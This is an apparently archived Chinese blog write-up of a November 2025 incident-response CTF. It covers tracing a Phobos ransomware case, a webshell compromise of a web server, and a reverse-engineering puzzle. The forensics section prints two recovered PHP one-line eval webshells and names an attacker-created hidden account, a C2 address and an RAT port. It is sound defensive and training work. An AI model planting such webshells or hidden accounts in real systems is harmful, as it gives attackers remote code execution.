---
title: 2025年Solar应急响应公益月赛-11月 n0o0b
author: n0o0b
blog_name: n0o0b's blog - 程序可以逆向，人生可以吗
blog_url: https://www.n0o0b.com/
source_url: https://www.n0o0b.com/archives/solar-11
published_at: '2027-01-01'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- writeup
summary: 勒索病毒 2700勒索病毒排查 任务1:此勒索家族名称是什么？ 此勒索家族×
license: 版权归原作者所有
content_hash: sha256:640fae495ca32c1fffa9337d8c48d194f3071f88e42a82ed04da8be04dd1bc49
---

> **原文标题**：2025年Solar应急响应公益月赛-11月 n0o0b
> **作者 / 博客**：n0o0b（[n0o0b's blog - 程序可以逆向，人生可以吗](https://www.n0o0b.com/)）
> **原文链接**：<https://www.n0o0b.com/archives/solar-11>
> **发布日期**：2027-01-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 勒索病毒

## 2700勒索病毒排查

### 任务1:此勒索家族名称是什么？

> 此勒索家族名称是什么？可访问应急响应.com进行查询，大小写敏感，最终以flag{}提交

后缀`.id[4A30C4F9-3524].[[email protected]].2700`

![image-20251129122156047](https://oss.n0o0b.com/img/202511291221096.png)

根据域名memeware.net可在`应急响应.com`搜索到Phobos

![image-20251129122455048](https://oss.n0o0b.com/img/202511291224193.png)

flag{Phobos}

### 任务2:勒索病毒预留的ID是什么

> 勒索病毒预留的ID是什么(预留ID为勒索组织恢复的凭证)，以flag{}提交，如有多个以&进行连接

加密勒索文件后缀id[4A30C4F9-3524]

flag{4A30C4F9-3524}

### 任务3:提交开始加密的时间

> 提交开始加密的时间，以flag{2025/1/1 11:11}格式提交

查看勒索文件创建时间

![image-20251129122810326](https://oss.n0o0b.com/img/202511291228388.png)

flag{2025/11/19 14:31}

### 任务4:提交flag

> 访问：[应急响应.com](http://xn--vvr70uba61n.com) 找到此家族恢复工具进行恢复，提交C:\Users\Solar\Desktop\lSimulation_Desktop_Files\flag.txt文件中的flag

![image-20251129123029802](https://oss.n0o0b.com/img/202511291230864.png)

### 任务5:提交发送邮件的邮箱

> 提交C:\Users\Solar\Desktop\工具\mail 发送邮件的邮箱，以flag{[[email protected]](/cdn-cgi/l/email-protection)}格式提交

[[email protected]](/cdn-cgi/l/email-protection#0f3e36373c363d363d3d3c4f7e7e216c6062)

![image-20251129125259970](https://oss.n0o0b.com/img/202511291253026.png)

flag{[[email protected]](/cdn-cgi/l/email-protection)}

### 任务6:提交发送邮件的IP

> 提交C:\Users\Solar\Desktop\工具\mail 发送邮件的IP，以flag{x.x.x.x}格式提交

X-Originating-IP：39.91.141.213

![image-20251129131202994](https://oss.n0o0b.com/img/202511291312088.png)

flag{39.91.141.213}

### 任务7:提交钓鱼附件中的C2地址

> 提交钓鱼附件中的C2地址，以flag{x.x.x.x}格式提交

cs马，c2:182.9.80.123

![image-20251129130046188](https://oss.n0o0b.com/img/202511291300322.png)

flag{182.9.80.123}

### 任务8:提交flag

> 部分数据丢失，好在运维之前做了备份，使用C:\Users\Solar\Desktop\工具\diskgenus恢复C:\Users\Solar\Desktop\工具\backup中的备份内：C:\Users\Solar\Desktop\flag.bak文件，提交其flag

镜像备份文件

![image-20251129130446401](https://oss.n0o0b.com/img/202511291304471.png)

直接拖进去找到flag.bak：flag{92047522e5080bad36eda9d29d5a163e}

![image-20251129130846658](https://oss.n0o0b.com/img/202511291308804.png)

# 应急响应

## emergency

### 任务1:提交黑客的IP地址

> 提交格式为flag{0.0.0.0}

查看nginx日志access.log，10.0.100.69在扫路由

![image-20251129132930993](https://oss.n0o0b.com/img/202511291329073.png)

flag{10.0.100.69}

### 任务2:提交黑客初始连接的PHP一句话木马密码

> 提交格式为flag{abc}

分析日志，找到POST上传文件位置

![image-20251129133452693](https://oss.n0o0b.com/img/202511291334763.png)

可以发现config.cache.php序列化写入了一句话木马

![image-20251129133438395](https://oss.n0o0b.com/img/202511291334451.png)

密码为shell

流量包中也可以看到

![image-20251129145051510](https://oss.n0o0b.com/img/202511291450577.png)

### 任务3:提交黑客通过初始连接一句话木马后创建新的一句话木马文件的MD5

> 提交格式为flag{md5}

找到网站根目录，打开文件后缀，找到.config.php，.隐藏文件一眼木马，时间是比config.cache.php晚的

```php
<?php @eval($_POST["4aad625950d058c24711560e5f8445b9"]); ?>
```

![image-20251129132000145](https://oss.n0o0b.com/img/202511291320218.png)

计算文件md5

![image-20251129134148653](https://oss.n0o0b.com/img/202511291341693.png)

flag{91a29f36879b024d661851b7765f3969}

欸，发现不对，分析流量发现还上传了一个shell.php

![image-20251129152434708](https://oss.n0o0b.com/img/202511291524796.png)

```php
<?php @eval($_POST["qsnctf_2025_lab"]); ?>
```

![image-20251129152507530](https://oss.n0o0b.com/img/202511291525605.png)

### 任务4:提交黑客创建的不死马的密码

> 提交格式为flag{md5}

找到如下包，蚁剑文件写入操作

![image-20251129145746659](https://oss.n0o0b.com/img/202511291457735.png)

文件名为bsm.php

![image-20251129145948435](https://oss.n0o0b.com/img/202511291459500.png)

写入不死马，密码为4aad625950d058c24711560e5f8445b9

![image-20251129150034598](https://oss.n0o0b.com/img/202511291500697.png)

### 任务5:提交黑客上传的恶意文件（远程控制木马）的名称

> 提交格式为flag{abc.exe}

定位到.exe可执行程序

![image-20251129150523189](https://oss.n0o0b.com/img/202511291505316.png)

找到上一个包，即文件上传操作

![image-20251129150623941](https://oss.n0o0b.com/img/202511291506020.png)

可以发现上传文件名为shell.exe

![image-20251129150724381](https://oss.n0o0b.com/img/202511291507449.png)

### 任务6:提交黑客上传的恶意文件（远程控制木马）的MD5

> 提交格式为flag{md5}

对上传内容计算md5：0410284ea74b11d26f868ead6aa646e1

![image-20251129150901688](https://oss.n0o0b.com/img/202511291509792.png)

### 任务7:提交黑客上传的恶意文件（远程控制木马）的端口

> 提交格式为flag{1234}

沙箱分析，端口4444

![image-20251129151442416](https://oss.n0o0b.com/img/202511291514562.png)

### 任务8:请提交黑客创建用户账户的用户名

> 提交格式为flag{username}

事件查看器筛选4720，创建hidden$用户

![image-20251129151328428](https://oss.n0o0b.com/img/202511291513566.png)

### 任务9:请提交黑客创建用户账户的密码

> 提交格式为flag{password}

创建用户走的蚁剑，如下包

![image-20251129151731724](https://oss.n0o0b.com/img/202511291517854.png)

P@ssw0rd123

![image-20251129151804485](https://oss.n0o0b.com/img/202511291518608.png)

### 任务10:请提交黑客创建用户账户的时间

> 任务类型：静态Flag
>
> flag{2025/01/01 01:00:00}

2025/11/20 16:13:32

# 逆向

## 3_idiots

读取HKCU\Software\solar_202511中pswd键的值，在后最里层if结构中会jmp qword_140004210，而在第二层if中sub_140002110函数

![image-20251129161726315](https://oss.n0o0b.com/img/202511291617374.png)

将qword_140004210设为0，随后有个SEH(windows异常处理)

![image-20251129164553651](https://oss.n0o0b.com/img/202511291645694.png)

![image-20251129165300083](https://oss.n0o0b.com/img/202511291653139.png)

qword_140004210为0，jmp 0，rip为0，触发异常进入sub_7FF7410D1EE0

![image-20251129162754711](https://oss.n0o0b.com/img/202511291627777.png)

![image-20251129170147577](https://oss.n0o0b.com/img/202511291701631.png)

sub_7FF7410D1EE0是个双sha3_256校验，data是四位，也是之前读注册表的那个pswd键的值

![image-20251129170453153](https://oss.n0o0b.com/img/202511291704240.png)

爆破这个四位data

```python
# 需要 Python 3.6+ （哈希函数使用 hashlib.sha3_256）
import hashlib
import itertools

# 这是从反汇编中提取的 32 字节常量（C 源中是有符号 byte 列表），先把它写成十进制或十六进制：
v2_signed = [
    -102, -67, -68,   88,  121,   42,  126, -101,
     -1,   34,   73, -123,   79,   10,   30,   44,
     11,  -53,   40,  -40, -109,  -23,   80,   -5,
    -18,   47,  125,   58,  -67,   -6,  -99,  -22
]

# 转换为无符号字节序列（0..255）
target = bytes([(x + 256) % 256 for x in v2_signed])

hex_chars = '0123456789abcdef'

def double_sha3_256(b):
    return hashlib.sha3_256(hashlib.sha3_256(b).digest()).digest()

found = []
for combo in itertools.product(hex_chars, repeat=4):
    s = ''.join(combo)          # 4-char ASCII，例如 "1a2b"
    b = s.encode('ascii')       # 程序中把每个 wchar 的低字节作为字节 -> 这就是 ASCII bytes
    if double_sha3_256(b) == target:
        found.append(s)

if found:
    print("找到符合的输入（可能有多个）：")
    for f in found:
        print(f)
else:
    print("未找到匹配项。")
```

解出fade，直接写入注册表运行拿结果

![image-20251129161402746](https://oss.n0o0b.com/img/202511291614853.png)

MD5大写

![image-20251129170845972](https://oss.n0o0b.com/img/202511291708040.png)

其实静态储存有如下两段

```txt
回答正确!
提交内容为flag{变量pswd的值的md4大写十六进制}

回答正确!
提交内容为flag{变量pswd的值的sha256小写十六进制}
```

但会把第一段lpText的`4`改成`5`

![image-20251129171020844](https://oss.n0o0b.com/img/202511291710878.png)
